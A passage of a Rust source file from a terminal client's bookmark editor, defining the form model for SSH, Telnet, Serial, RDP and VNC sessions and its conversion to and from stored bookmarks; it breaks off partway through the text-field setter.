//! The bookmark editor's data model, free of gpui: every field as plain text / bool / enum,
//! conversion to and from the store's `Bookmark` (unknown fields survive), and validation.
//! Secrets are not part of the model; the view holds them in masked fields only.

pub use super::ref_form::{RefForm, field_id, parse_field_id};
use nekoterm_core::ssh::{KeyFileInfo, valid_host, valid_user};
use nekoterm_store::Bookmark;
use nekoterm_store::model::{
    AuthMethod, InlineHost, JumpHost, LocalSession, PortForward, Proxy, RdpClipboardMode,
    RdpSecurityMode, RdpSession, Session, SshSession, SshTransport, TransportOptions, VncSession,
    default_auth_order,
};
use nekoterm_store::secrets::slots;
use nekoterm_store::util::has_control_chars;
use std::collections::BTreeMap;

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Kind {
    Ssh,
    Local,
    Telnet,
    Serial,
    Rdp,
    Vnc,
    /// A session type this version does not know; shown read-only ("not supported by this
    /// version"), never connected, never rewritten.
    Other(String),
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ProxyChoice {
    None,
    Socks5,
    Http,
    Command,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum FwdKind {
    Local,
    Remote,
    Dynamic,
}

pub type AuthEntry = (AuthMethod, bool);

#[derive(Clone, Debug, PartialEq)]
pub struct HopForm {
    /// Stable id of an inline hop (its secrets live under it); empty for a reference.
    pub id: String,
    pub is_ref: bool,
    pub bookmark_id: String,
    pub host: String,
    pub port: String,
    pub user: String,
    pub key_path: String,
    pub use_agent: bool,
    pub auth: Vec<AuthEntry>,
}

#[derive(Clone, Debug, PartialEq)]
pub struct FwdForm {
    pub name: String,
    pub kind: FwdKind,
    pub bind_host: String,
    pub bind_port: String,
    pub dest_host: String,
    pub dest_port: String,
}

#[derive(Clone, Debug, PartialEq)]
pub struct FormModel {
    pub kind: Kind,
    /// The slots whose password comes from a password manager; a slot not here is "Saved in
    /// NekoTerm". Only the slots of [`FormModel::ref_slots`] are written.
    pub refs: BTreeMap<String, RefForm>,
    pub title: String,
    pub group_id: Option<String>,
    pub color: String,
    /// The environment label id (Production, Staging, Development or a custom one).
    pub env_label: Option<String>,
    pub description: String,
    pub tags: String,
    // SSH
    pub host: String,
    pub port: String,
    pub username: String,
    pub auth: Vec<AuthEntry>,
    pub key_path: String,
    pub cert_path: String,
    pub use_agent: bool,
    pub agent_path: String,
    pub jumps: Vec<HopForm>,
    pub proxy: ProxyChoice,
    pub proxy_host: String,
    pub proxy_port: String,
    pub proxy_user: String,
    pub proxy_command: String,
    pub keepalive_interval: String,
    pub keepalive_max: String,
    pub legacy: bool,
    /// X11 forwarding (off / restricted / trusted).
    pub x11: nekoterm_store::model::X11Mode,
    /// Forward the local SSH agent to the remote host.
    pub agent_forwarding: bool,
    /// The "Session" choice: plain SSH, Mosh or Eternal Terminal (or a newer version's, kept as it is).
    pub transport: SshTransport,
    /// `LOW:HIGH` or one port; empty is the usual range.
    pub mosh_ports: String,
    pub et_port: String,
    pub server_path: String,
    pub session_address: String,
    /// Fields of the transport options this version does not know.
    transport_extra: serde_json::Map<String, serde_json::Value>,
    pub forwards: Vec<FwdForm>,
    pub term: String,
    // shared by SSH and Local
    pub start_dir: String,
    pub startup_input: String,
    pub env: Vec<(String, String)>,
    // Local
    pub shell: String,
    /// The shell's arguments, one per entry (edited in a list window, as in Settings).
    pub args: Vec<String>,
    // telnet, serial and logging (see `streams::form`)
    pub st: crate::streams::form::StreamForm,
    // RDP / VNC
    pub rdp_domain: String,
    pub rdp_width: String,
    pub rdp_height: String,
    pub rdp_tls_accept_self_signed: bool,
    pub rdp_security_mode: RdpSecurityMode,
    pub rdp_clipboard_mode: RdpClipboardMode,
    pub rdp_clipboard_images: bool,
    pub rdp_play_sound: bool,
    pub rdp_dynamic_resize: bool,
    pub rdp_gfx: Option<bool>,
    pub vnc_quality: nekoterm_core::remote_desktop::VncQuality,
    pub vnc_dynamic_resize: bool,
    pub rd_view_only: bool,
    pub rd_scale_to_fit: bool,
    // overrides
    pub profile_id: Option<String>,
    pub theme_id: Option<String>,
    pub font_family: String,
    pub font_size: String,
    // read-only info for unsupported types
    pub other_info: Vec<(String, String)>,
}

pub const ALL_AUTH: [AuthMethod; 3] = [
    AuthMethod::PublicKey,
    AuthMethod::Password,
    AuthMethod::KeyboardInteractive,
];

pub fn auth_label(a: AuthMethod) -> &'static str {
    match a {
        AuthMethod::PublicKey => "Public key",
        AuthMethod::Password => "Password",
        AuthMethod::KeyboardInteractive => "Keyboard-interactive",
    }
}

pub fn auth_entries(order: &[AuthMethod]) -> Vec<AuthEntry> {
    let mut v: Vec<AuthEntry> = Vec::new();
    for a in order {
        if !v.iter().any(|(x, _)| x == a) {
            v.push((*a, true));
        }
    }
    for a in ALL_AUTH {
        if !v.iter().any(|(x, _)| *x == a) {
            v.push((a, false));
        }
    }
    v
}

pub fn auth_order(entries: &[AuthEntry]) -> Vec<AuthMethod> {
    entries
        .iter()
        .filter(|(_, on)| *on)
        .map(|(a, _)| *a)
        .collect()
}

pub fn is_loopback_bind(s: &str) -> bool {
    matches!(s.trim(), "" | "127.0.0.1" | "localhost" | "::1")
}

/// Inline guidance shown under the SSH Key file field when a FIDO2 hardware security key is
/// detected on disk.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct SecurityKeyNotice {
    pub info: String,
    pub agent_warning: Option<String>,
}

/// Derive the inline info badge and optional non-blocking warning for an inspected SSH key file.
pub fn security_key_notice(
    info: Option<&KeyFileInfo>,
    use_agent: bool,
) -> Option<SecurityKeyNotice> {
    let info = info.filter(|k| k.is_security_key)?;
    let badge = format!(
        "Hardware security key ({}) — authenticates via SSH agent",
        info.algorithm
    );
    let agent_warning = (!use_agent)
        .then(|| "Enable 'Offer keys from the SSH agent' to use this security key".to_string());
    Some(SecurityKeyNotice {
        info: badge,
        agent_warning,
    })
}

/// Generation-guarded state for asynchronous SSH key-file inspection so stale background callbacks
/// from earlier paths or non-SSH bookmark kinds are ignored.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct KeyInspectState {
    pub key_inspect_gen: u64,
    last_path: Option<String>,
    pub info: Option<KeyFileInfo>,
}

impl KeyInspectState {
    /// Advance inspection state for `(is_ssh, raw_path)`. Returns `Some((gen, trimmed_path))` when
    /// a new background inspection should be spawned, or `None` when no inspection is needed.
    pub fn begin_for(&mut self, is_ssh: bool, raw_path: &str) -> Option<(u64, String)> {
        if !is_ssh {
            self.key_inspect_gen = self.key_inspect_gen.wrapping_add(1);
            self.last_path = None;
            self.info = None;
            return None;
        }
        let trimmed = raw_path.trim().to_string();
        if self.last_path.as_deref() == Some(trimmed.as_str()) {
            return None;
        }
        self.last_path = Some(trimmed.clone());
        self.info = None;
        self.key_inspect_gen = self.key_inspect_gen.wrapping_add(1);
        if trimmed.is_empty() {
            return None;
        }
        Some((self.key_inspect_gen, trimmed))
    }

    /// Apply a completed background inspection only if its generation, bookmark kind, and path
    /// still match the current editor state. Returns `true` when accepted and state changed.
    pub fn apply(
        &mut self,
        done_gen: u64,
        done_path: &str,
        is_ssh: bool,
        current_raw_path: &str,
        info: Option<KeyFileInfo>,
    ) -> bool {
        if done_gen != self.key_inspect_gen || !is_ssh || current_raw_path.trim() != done_path {
            return false;
        }
        if self.info == info {
            return false;
        }
        self.info = info;
        true
    }
}

fn opt(s: &str) -> Option<String> {
    let t = s.trim();
    (!t.is_empty()).then(|| t.to_string())
}

fn new_hop() -> HopForm {
    HopForm {
        id: nekoterm_store::util::new_id(),
        is_ref: false,
        bookmark_id: String::new(),
        host: String::new(),
        // Empty: 22 is the placeholder (as the main form's port), so typing replaces it.
        port: String::new(),
        user: String::new(),
        key_path: String::new(),
        use_agent: true,
        auth: auth_entries(&default_auth_order()),
    }
}

impl HopForm {
    pub fn new_inline() -> HopForm {
        new_hop()
    }
    pub fn new_ref() -> HopForm {
        HopForm {
            id: String::new(),
            is_ref: true,
            ..new_hop()
        }
    }
}

impl FwdForm {
    pub fn new() -> FwdForm {
        FwdForm {
            name: String::new(),
            kind: FwdKind::Local,
            bind_host: String::new(),
            bind_port: String::new(),
            dest_host: String::new(),
            dest_port: String::new(),
        }
    }
}

impl Default for FwdForm {
    fn default() -> Self {
        FwdForm::new()
    }
}

impl FormModel {
    /// A blank form for a new SSH bookmark.
    pub fn new_ssh(group_id: Option<String>) -> FormModel {
        FormModel::from_bookmark(&{
            // The store's default order: password before keyboard-interactive, kept even when
            // ssh_config is loaded unless it sets PreferredAuthentications for the host
            // (`connect::mapping`). With a saved password the login is automatic. A server that
            // only offers keyboard-interactive (PAM) gets the saved password for one hidden
            // password prompt on the target host, once per attempt, and only while the password
            // method is on for that host; codes, several prompts and jump hosts are always asked
            // (`connect::prompter`).
            let mut b = Bookmark::new("", Session::Ssh(SshSession::default()));
            b.group_id = group_id;
            b
        })
        .with_default_port()
    }

    /// A new bookmark from a quick connect (Save as bookmark): the same as `from_bookmark`, with
    /// the usual port shown as a placeholder (see `with_default_port`).
    pub fn from_prefill(b: &Bookmark) -> FormModel {
        FormModel::from_bookmark(b).with_default_port()
    }

    /// The port field of a new SSH bookmark is empty when it is the usual 22 and shows 22 as a
    /// placeholder, so typing replaces it instead of adding to it (`apply_to` stores 22 for an
    /// empty port). Another port stays as it is.
    fn with_default_port(mut self) -> FormModel {
        if self.kind == Kind::Ssh {
            if self.port.trim() == "22" {
                self.port = String::new();
            }
            // A jump host typed in the form is the same: empty means 22.
            for h in self.jumps.iter_mut().filter(|h| !h.is_ref) {
                if h.port.trim() == "22" {
                    h.port = String::new();
                }
            }
        }
        self
    }

    /// Whether the form holds something other than `other`, where an empty SSH port (or jump host
    /// port) and 22 are the same thing: a form edited here and the bookmark read back after a save
    /// do not differ because one shows 22 as a placeholder.
    pub fn differs_from(&self, other: &FormModel) -> bool {
        self.clone().with_default_port() != other.clone().with_default_port()
    }

    pub fn from_bookmark(b: &Bookmark) -> FormModel {
        let mut m = FormModel {
            kind: Kind::Ssh,
            refs: b
                .external_refs
                .iter()
                .filter(|(slot, _)| is_ref_slot(slot))
                .map(|(slot, r)| (slot.clone(), RefForm::from_stored(r)))
                .collect(),
            title: b.title.clone(),
            group_id: b.group_id.clone(),
            color: b.color.clone().unwrap_or_default(),
            env_label: b.env_label().map(str::to_string),
            description: b.description.clone(),
            tags: b.tags.join(", "),
            host: String::new(),
            port: "22".into(),
            username: String::new(),
            auth: auth_entries(&default_auth_order()),
            key_path: String::new(),
            cert_path: String::new(),
            use_agent: true,
            agent_path: String::new(),
            jumps: Vec::new(),
            proxy: ProxyChoice::None,
            proxy_host: String::new(),
            proxy_port: "1080".into(),
            proxy_user: String::new(),
            proxy_command: String::new(),
            keepalive_interval: String::new(),
            keepalive_max: String::new(),
            legacy: false,
            x11: nekoterm_store::model::X11Mode::Off,
            agent_forwarding: false,
            transport: SshTransport::Ssh,
            mosh_ports: String::new(),
            et_port: String::new(),
            server_path: String::new(),
            session_address: String::new(),
            transport_extra: Default::default(),
            forwards: Vec::new(),
            term: "xterm-256color".into(),
            start_dir: String::new(),
            startup_input: String::new(),
            env: Vec::new(),
            shell: String::new(),
            args: Vec::new(),
            st: Default::default(),
            rdp_domain: String::new(),
            rdp_width: "1280".into(),
            rdp_height: "720".into(),
            rdp_tls_accept_self_signed: false,
            rdp_security_mode: RdpSecurityMode::Auto,
            rdp_clipboard_mode: RdpClipboardMode::Off,
            rdp_clipboard_images: false,
            rdp_play_sound: false,
            rdp_dynamic_resize: true,
            rdp_gfx: None,
            vnc_quality: nekoterm_core::remote_desktop::VncQuality::High,
            vnc_dynamic_resize: false,
            rd_view_only: false,
            rd_scale_to_fit: true,
            profile_id: b.profile_id.clone(),
            theme_id: b.override_str("theme_id").map(str::to_string),
            font_family: b
                .override_str("font_family")
                .unwrap_or_default()
                .to_string(),
            font_size: b
                .override_f64("font_size")
                .map(|f| format!("{f}"))
                .unwrap_or_default(),
            other_info: Vec::new(),
        };
        match &b.session {
            Session::Ssh(s) => {
                m.host = s.host.clone();
                m.port = s.port.to_string();
                m.username = s.username.clone();
                m.auth = auth_entries(&s.auth_order);
                m.key_path = s.key_path.clone().unwrap_or_default();
                m.cert_path = s.certificate_path.clone().unwrap_or_default();
                m.use_agent = s.use_agent;
                m.agent_path = s.agent_path.clone().unwrap_or_default();
                m.jumps = s
                    .jump_chain
                    .iter()
                    .map(|j| match j {
                        JumpHost::Bookmark { bookmark_id } => HopForm {
                            bookmark_id: bookmark_id.clone(),
                            ..HopForm::new_ref()
                        },
                        JumpHost::Inline(h) => HopForm {
                            id: h.id.clone(),
                            is_ref: false,
                            bookmark_id: String::new(),
                            host: h.host.clone(),
                            port: h.port.to_string(),
                            user: h.username.clone(),
                            key_path: h.key_path.clone().unwrap_or_default(),
                            use_agent: h.use_agent,
                            auth: auth_entries(&h.auth_order),
                        },
                    })
                    .collect();
                match &s.proxy {
                    Some(Proxy::Socks5 {
                        host,
                        port,
                        username,
                    })
                    | Some(Proxy::Http {
                        host,
                        port,
                        username,
                    }) => {
                        m.proxy = if matches!(s.proxy, Some(Proxy::Socks5 { .. })) {
                            ProxyChoice::Socks5
                        } else {
                            ProxyChoice::Http
                        };
                        m.proxy_host = host.clone();
                        m.proxy_port = port.to_string();
                        m.proxy_user = username.clone().unwrap_or_default();
                    }
                    Some(Proxy::Command { command }) => {
                        m.proxy = ProxyChoice::Command;
                        m.proxy_command = command.clone();
                    }
                    None => {}
                }
                m.keepalive_interval = s
                    .keepalive_interval_secs
                    .map(|v| v.to_string())
                    .unwrap_or_default();
                m.keepalive_max = s.keepalive_max.map(|v| v.to_string()).unwrap_or_default();
                m.legacy = s.legacy_algorithms;
                m.x11 = s.x11;
                m.agent_forwarding = s.agent_forwarding;
                let o = &s.transport_options;
                m.transport = s.transport.clone();
                m.mosh_ports = o
                    .udp_ports
                    .map(|(l, h)| {
                        if l == h {
                            l.to_string()
                        } else {
                            format!("{l}:{h}")
                        }
                    })
                    .unwrap_or_default();
                m.et_port = o.et_port.map(|p| p.to_string()).unwrap_or_default();
                m.server_path = o.server_path.clone().unwrap_or_default();
                m.session_address = o.session_address.clone().unwrap_or_default();
                m.transport_extra = o.extra.clone();
                m.forwards = s
                    .forwards
                    .iter()
                    .map(|f| match f {
                        PortForward::Local {
                            name,
                            bind_host,
                            bind_port,
                            dest_host,
                            dest_port,
                        }
                        | PortForward::Remote {
                            name,
                            bind_host,
                            bind_port,
                            dest_host,
                            dest_port,
                        } => FwdForm {
                            name: name.clone(),
                            kind: if matches!(f, PortForward::Local { .. }) {
                                FwdKind::Local
                            } else {
                                FwdKind::Remote
                            },
                            bind_host: bind_host.clone().unwrap_or_default(),
                            bind_port: bind_port.to_string(),
                            dest_host: dest_host.clone(),
                            dest_port: if *dest_port == 0 {
                                String::new()
                            } else {
                                dest_port.to_string()
                            },
                        },
                        PortForward::Dynamic {
                            name,
                            bind_host,
                            bind_port,
                        } => FwdForm {
                            name: name.clone(),
                            kind: FwdKind::Dynamic,
                            bind_host: bind_host.clone().unwrap_or_default(),
                            bind_port: bind_port.to_string(),
                            dest_host: String::new(),
                            dest_port: String::new(),
                        },
                    })
                    .collect();
                m.term = s.term.clone();
                m.start_dir = s.start_directory.clone().unwrap_or_default();
                m.startup_input = s.startup_input.clone().unwrap_or_default();
                m.env = s.env.iter().map(|(k, v)| (k.clone(), v.clone())).collect();
            }
            Session::Local(l) => {
                m.kind = Kind::Local;
                m.shell = l.shell.clone().unwrap_or_default();
                m.args = l.args.clone();
                m.start_dir = l.start_directory.clone().unwrap_or_default();
                m.startup_input = l.startup_input.clone().unwrap_or_default();
                m.env = l.env.iter().map(|(k, v)| (k.clone(), v.clone())).collect();
            }
            Session::Telnet(t) => {
                m.kind = Kind::Telnet;
                m.host = t.host.clone();
                m.port = t.port.to_string();
                m.username = t.login_user().to_string();
                m.term = t.term.clone();
                m.env = t.env.iter().map(|(k, v)| (k.clone(), v.clone())).collect();
                m.st.load_telnet(t);
            }
            Session::Serial(s) => {
                m.kind = Kind::Serial;
                m.st.load_serial(s);
            }
            Session::Rdp(r) => {
                m.kind = Kind::Rdp;
                m.host = r.host.clone();
                m.port = r.port.to_string();
                m.username = r.username.clone();
                m.rdp_domain = r.domain.clone().unwrap_or_default();
                m.rdp_width = r.width.to_string();
                m.rdp_height = r.height.to_string();
                m.rdp_tls_accept_self_signed = r.tls_accept_self_signed;
                m.rdp_security_mode = r.security_mode;
                m.rdp_clipboard_mode = r.clipboard_mode;
                m.rdp_clipboard_images =
                    r.clipboard_mode != RdpClipboardMode::Off && r.clipboard_images;
                m.rdp_play_sound = r.play_sound;
                m.rdp_dynamic_resize = r.dynamic_resize;
                m.rdp_gfx = r.gfx;
                m.rd_view_only = r.view_only;
                m.rd_scale_to_fit = r.scale_to_fit;
            }
            Session::Vnc(v) => {
                m.kind = Kind::Vnc;
                m.host = v.host.clone();
                m.port = v.port.to_string();
                m.username = v.username.clone();
                m.rd_view_only = v.view_only;
                m.rd_scale_to_fit = v.scale_to_fit;
                m.rdp_tls_accept_self_signed = v.tls_accept_self_signed;
                m.vnc_quality =
                    nekoterm_core::remote_desktop::VncQuality::parse_lenient(&v.quality);
                m.vnc_dynamic_resize = v.dynamic_resize;
            }
            other => {
                m.kind = Kind::Other(other.kind_str());
                let v = serde_json::to_value(other).unwrap_or_default();
                let mut info = Vec::new();
                for (label, key) in [
                    ("Host", "host"),
                    ("Port", "port"),
                    ("User name", "username"),
                    ("Serial port", "path"),
                ] {
                    if let Some(x) = v.get(key) {
                        let t = match x {
                            serde_json::Value::String(s) if !s.is_empty() => s.clone(),
                            serde_json::Value::Number(n) => n.to_string(),
                            _ => continue,
                        };
                        info.push((label.to_string(), t));
                    }
                }
                m.other_info = info;
            }
        }
        m.st.load_log(b.log.as_ref());
        // An entry in a slot this bookmark does not have gets no row; `apply_to` keeps it stored.
        m.prune_refs();
        m
    }

    /// Change the kind of a new bookmark, moving the port to the new kind's default when it still
    /// holds the old kind's default.
    pub fn set_kind(&mut self, k: Kind) {
        let default_port = |k: &Kind| match k {
            Kind::Ssh => "22",
            Kind::Telnet => "23",
            Kind::Rdp => "3389",
            Kind::Vnc => "5900",
            _ => "",
        };
        if self.port.trim() == default_port(&self.kind) || self.port.trim().is_empty() {
            let p = default_port(&k);
            if k == Kind::Ssh {
                // SSH shows its port as a placeholder (see `new_ssh`).
                self.port = String::new();
            } else if !p.is_empty() {
                self.port = p.into();
            }
        }
        self.kind = k;
    }

    /// Write the form into `b`, keeping every field the form does not own (unknown `extra`
    /// maps, ...). A form of an unsupported kind changes nothing.
    pub fn apply_to(&self, b: &mut Bookmark) {
        if matches!(self.kind, Kind::Other(_)) {
            return;
        }
        let kind_before = b.kind_str().to_string();
        // Read before the session is replaced: the slots `b` had a row for.
        let had_rows = if b.external_refs.is_empty() {
            Vec::new()
        } else {
            FormModel::from_bookmark(b).ref_slots()
        };
        b.title = self.title.trim().to_string();
        b.group_id = self.group_id.clone();
        let c = self.color.trim();
        b.color = (!c.is_empty()).then(|| normalize_hex(c).unwrap_or_else(|| c.to_string()));
        b.set_env_label(self.env_label.as_deref());
        b.description = self.description.clone();
        b.tags = self
            .tags
            .split(',')
            .map(|t| t.trim().to_string())
            .filter(|t| !t.is_empty())
            .collect();
        b.profile_id = self.profile_id.clone();
        b.set_override(
            "theme_id",
            self.theme_id.clone().map(serde_json::Value::from),
        );
        b.set_override(
            "font_family",
            opt(&self.font_family).map(serde_json::Value::from),
        );
        // The store accepts 1 to 200; the terminal shows 6 to 72 (clamped). Keep what shows.
        b.set_override(
            "font_size",
            self.font_size
                .trim()
                .parse::<f32>()
                .ok()
                .filter(|f| f.is_finite())
                .and_then(|f| {
                    // Through text, so 13.1 stays 13.1 and not the f32 neighbour of it.
                    let c = crate::appearance::clamp_font_size(f);
                    let d = format!("{c}").parse::<f64>().unwrap_or(f64::from(c));
                    serde_json::Number::from_f64(d)
                })
                .map(serde_json::Value::Number),
        );
        b.log = self.st.log_overrides(b.log.take());
        let env: BTreeMap<String, String> = self
            .env
            .iter()
            .filter(|(k, _)| !k.trim().is_empty())
            .map(|(k, v)| (k.trim().to_string(), v.clone()))
            .collect();
        match self.kind {
            Kind::Ssh => {
                let mut s = match std::mem::replace(
                    &mut b.session,
                    Session::Local(LocalSession::default()),
                ) {
                    Session::Ssh(s) => s,
                    _ => SshSession::default(),
                };
                self.apply_ssh(&mut s, env);
                b.session = Session::Ssh(s);
            }
            Kind::Local => {
                let mut l = match std::mem::replace(
                    &mut b.session,
                    Session::Local(LocalSession::default()),
                ) {
                    Session::Local(l) => l,
                    _ => LocalSession::default(),
                };
                l.shell = opt(&self.shell);
                l.args = self.args.clone();
                l.start_directory = opt(&self.start_dir);
                l.startup_input = opt(&self.startup_input);
                l.env = env;
                b.session = Session::Local(l);
            }
            Kind::Telnet => {
                let mut t = match std::mem::replace(
                    &mut b.session,
                    Session::Local(LocalSession::default()),
                ) {
                    Session::Telnet(t) => t,
                    _ => nekoterm_store::model::TelnetSession::default(),
                };
                self.st.apply_telnet(
                    &mut t,
                    &self.host,
                    &self.port,
                    &self.term,
                    &self.username,
                    env,
                );
                b.session = Session::Telnet(t);
            }
            Kind::Serial => {
                let mut s = match std::mem::replace(
                    &mut b.session,
                    Session::Local(LocalSession::default()),
                ) {
                    Session::Serial(s) => s,
                    _ => nekoterm_store::model::SerialSession::default(),
                };
                self.st.apply_serial(&mut s);
                b.session = Session::Serial(s);
            }
            Kind::Rdp => {
                let mut r = match std::mem::replace(
                    &mut b.session,
                    Session::Local(LocalSession::default()),
                ) {
                    Session::Rdp(r) => r,
                    _ => RdpSession::default(),
                };
                r.host = self.host.trim().to_string();
                r.port = self.port.trim().parse().unwrap_or(3389);
                r.username = self.username.trim().to_string();
                r.domain = opt(&self.rdp_domain);
                r.width = self.rdp_width.trim().parse().unwrap_or(1280);
                r.height = self.rdp_height.trim().parse().unwrap_or(720);
                r.tls_accept_self_signed = self.rdp_tls_accept_self_signed;
                r.security_mode = self.rdp_security_mode;
                r.clipboard_mode = self.rdp_clipboard_mode;
                r.clipboard_images =
                    self.rdp_clipboard_mode != RdpClipboardMode::Off && self.rdp_clipboard_images;
                r.play_sound = self.rdp_play_sound;
                r.dynamic_resize = self.rdp_dynamic_resize;
                r.gfx = self.rdp_gfx;
                r.view_only = self.rd_view_only;
                r.scale_to_fit = self.rd_scale_to_fit;
                b.session = Session::Rdp(r);
            }
            Kind::Vnc => {
                let mut v = match std::mem::replace(
                    &mut b.session,
                    Session::Local(LocalSession::default()),
                ) {
                    Session::Vnc(v) => v,
                    _ => VncSession::default(),
                };
                v.host = self.host.trim().to_string();
                v.port = self.port.trim().parse().unwrap_or(5900);
                v.username = self.username.trim().to_string();
                v.view_only = self.rd_view_only;
                v.scale_to_fit = self.rd_scale_to_fit;
                v.tls_accept_self_signed = self.rdp_tls_accept_self_signed;
                v.quality = self.vnc_quality.as_stored_str().to_string();
                v.dynamic_resize = self.vnc_dynamic_resize;
                b.session = Session::Vnc(v);
            }
            Kind::Other(_) => {}
        }
        // References: the form's, for the slots it has. An entry in a slot that had no row stays
        // as stored (another build wrote it) unless the type changed.
        let same_kind = b.kind_str() == kind_before;
        let rows = self.ref_slots();
        b.external_refs
            .retain(|slot, _| same_kind && !had_rows.contains(slot) && !rows.contains(slot));
        for slot in rows {
            if let Some(r) = self.refs.get(&slot) {
                b.external_refs.insert(slot, r.text());
            }
        }
    }

    /// The slots that can take a reference as the form stands.
    pub fn ref_slots(&self) -> Vec<String> {
        let mut v = Vec::new();
        match self.kind {
            Kind::Ssh => {
                v.push(slots::PASSWORD.to_string());
                v.push(slots::PASSPHRASE.to_string());
                if matches!(self.proxy, ProxyChoice::Socks5 | ProxyChoice::Http) {
                    v.push(slots::PROXY_PASSWORD.to_string());
                }
                for h in self.jumps.iter().filter(|h| !h.is_ref) {
                    v.push(slots::hop_password(&h.id));
                    v.push(slots::hop_passphrase(&h.id));
                }
            }
            Kind::Telnet | Kind::Rdp | Kind::Vnc => v.push(slots::PASSWORD.to_string()),
            _ => {}
        }
        v
    }

    /// Drop the references of slots that no longer exist (a removed jump host, another type).
    /// A proxy switched off keeps its entry until the bookmark is saved, so switching back
    /// brings it back.
    pub fn prune_refs(&mut self) {
        let mut keep = self.ref_slots();
        if self.kind == Kind::Ssh {
            keep.push(slots::PROXY_PASSWORD.to_string());
        }
        self.refs.retain(|slot, _| keep.contains(slot));
    }

    fn apply_ssh(&self, s: &mut SshSession, env: BTreeMap<String, String>) {
        s.host = self.host.trim().to_string();
        s.port = self.port.trim().parse().unwrap_or(22);
        s.username = self.username.trim().to_string();
        s.auth_order = auth_order(&self.auth);
        s.key_path = opt(&self.key_path);
        s.certificate_path = opt(&self.cert_path);
        s.use_agent = self.use_agent;
        s.agent_path = opt(&self.agent_path);
        let old_jumps = std::mem::take(&mut s.jump_chain);
        s.jump_chain = self
            .jumps
            .iter()
            .map(|h| {
                if h.is_ref {
                    return JumpHost::Bookmark {
                        bookmark_id: h.bookmark_id.clone(),
                    };
                }
                let old = old_jumps.iter().find_map(|j| match j {
                    JumpHost::Inline(o) if o.id == h.id => Some(o.clone()),
                    _ => None,
                });
                let extra = old.map(|o| o.extra).unwrap_or_default();
                JumpHost::Inline(InlineHost {
                    id: h.id.clone(),
                    host: h.host.trim().to_string(),
                    port: h.port.trim().parse().unwrap_or(22),
                    username: h.user.trim().to_string(),
                    auth_order: auth_order(&h.auth),
                    key_path: opt(&h.key_path),
                    use_agent: h.use_agent,
                    extra,
                })
            })
            .collect();
        s.proxy = match self.proxy {
            ProxyChoice::None => None,
            ProxyChoice::Socks5 => Some(Proxy::Socks5 {
                host: self.proxy_host.trim().to_string(),
                port: self.proxy_port.trim().parse().unwrap_or(1080),
                username: opt(&self.proxy_user),
            }),
            ProxyChoice::Http => Some(Proxy::Http {
                host: self.proxy_host.trim().to_string(),
                port: self.proxy_port.trim().parse().unwrap_or(8080),
                username: opt(&self.proxy_user),
            }),
            ProxyChoice::Command => Some(Proxy::Command {
                command: self.proxy_command.trim().to_string(),
            }),
        };
        s.keepalive_interval_secs = self.keepalive_interval.trim().parse().ok();
        s.keepalive_max = self.keepalive_max.trim().parse().ok();
        s.legacy_algorithms = self.legacy;
        s.x11 = self.x11;
        s.agent_forwarding = self.agent_forwarding;
        s.transport = self.transport.clone();
        s.transport_options = match &self.transport {
            SshTransport::Ssh => TransportOptions::default(),
            SshTransport::Mosh => TransportOptions {
                udp_ports: port_range(&self.mosh_ports).ok().flatten(),
                et_port: None,
                server_path: opt(&self.server_path),
                session_address: opt(&self.session_address),
                extra: self.transport_extra.clone(),
            },
            SshTransport::EternalTerminal => TransportOptions {
                udp_ports: None,
                et_port: self.et_port.trim().parse().ok(),
                server_path: opt(&self.server_path),
                session_address: opt(&self.session_address),
                extra: self.transport_extra.clone(),
            },
            SshTransport::Unknown(_) => TransportOptions {
                udp_ports: port_range(&self.mosh_ports).ok().flatten(),
                et_port: self.et_port.trim().parse().ok(),
                server_path: opt(&self.server_path),
                session_address: opt(&self.session_address),
                extra: self.transport_extra.clone(),
            },
        };
        s.start_directory = opt(&self.start_dir);
        s.startup_input = opt(&self.startup_input);
        s.env = env;
        s.term = opt(&self.term).unwrap_or_else(|| "xterm-256color".into());
        // An empty bind field means loopback only (`None`); that rule lives here and nowhere else.
        s.forwards = self
            .forwards
            .iter()
            .map(|f| {
                let name = f.name.trim().to_string();
                let bind_host = opt(&f.bind_host);
                let bind_port = f.bind_port.trim().parse().unwrap_or(0);
                let dest_host = f.dest_host.trim().to_string();
                let dest_port = f.dest_port.trim().parse().unwrap_or(0);
                match f.kind {
                    FwdKind::Local => PortForward::Local {
                        name,
                        bind_host,
                        bind_port,
                        dest_host,
                        dest_port,
                    },
                    FwdKind::Remote => PortForward::Remote {
                        name,
                        bind_host,
                        bind_port,
                        dest_host,
                        dest_port,
                    },
                    FwdKind::Dynamic => PortForward::Dynamic {
                        name,
                        bind_host,
                        bind_port,
                    },
                }
            })
            .collect();
    }

    // ------------------------------------------------- text field access

    /// Text of a form field by id (see `TEXT_IDS` and the list patterns).
    pub fn get_text(&self, id: &str) -> Option<String> {
        if let Some((slot, i)) = parse_field_id(id) {
            return self.refs.get(slot).and_then(|r| r.parts.get(i)).cloned();
        }
        let t = match id {
            "title" => &self.title,
            "color" => &self.color,
            "description" => &self.description,
            "tags" => &self.tags,
            "host" => &self.host,
            "port" => &self.port,
            "user" => &self.username,
            "key_path" => &self.key_path,
            "cert_path" => &self.cert_path,
            "agent_path" => &self.agent_path,
            "proxy_host" => &self.proxy_host,
            "proxy_port" => &self.proxy_port,
            "proxy_user" => &self.proxy_user,
            "proxy_command" => &self.proxy_command,
            "keepalive_interval" => &self.keepalive_interval,
            "keepalive_max" => &self.keepalive_max,
            "mosh_ports" => &self.mosh_ports,
            "et_port" => &self.et_port,
            "server_path" => &self.server_path,
            "session_address" => &self.session_address,
            "start_dir" => &self.start_dir,
            "startup_input" => &self.startup_input,
            "term" => &self.term,
            "shell" => &self.shell,
            "font_family" => &self.font_family,
            "font_size" => &self.font_size,
            "rdp_domain" => &self.rdp_domain,
            "rdp_width" => &self.rdp_width,
            "rdp_height" => &self.rdp_height,
            _ => return self.st.get_text(id).or_else(|| self.list_text(id)),
        };
        Some(t.clone())
    }

    pub fn set_text(&mut self, id: &str, v: &str) {
        if let Some((slot, i)) = parse_field_id(id) {
            if let Some(r) = self.refs.get_mut(slot) {
                r.set(i, v);
            }
            return;
        }
        let v = v.to_string();
        match id {
            "title" => self.title = v,
            "color" => self.color = v,
            "description" => self.description = v,
            "tags" => self.tags = v,
            "host" => self.host = v,
            "port" => self.port = v,
            "user" => self.username = v,
            "key_path" => self.key_path = v,
            "cert_path" => self.cert_path = v,
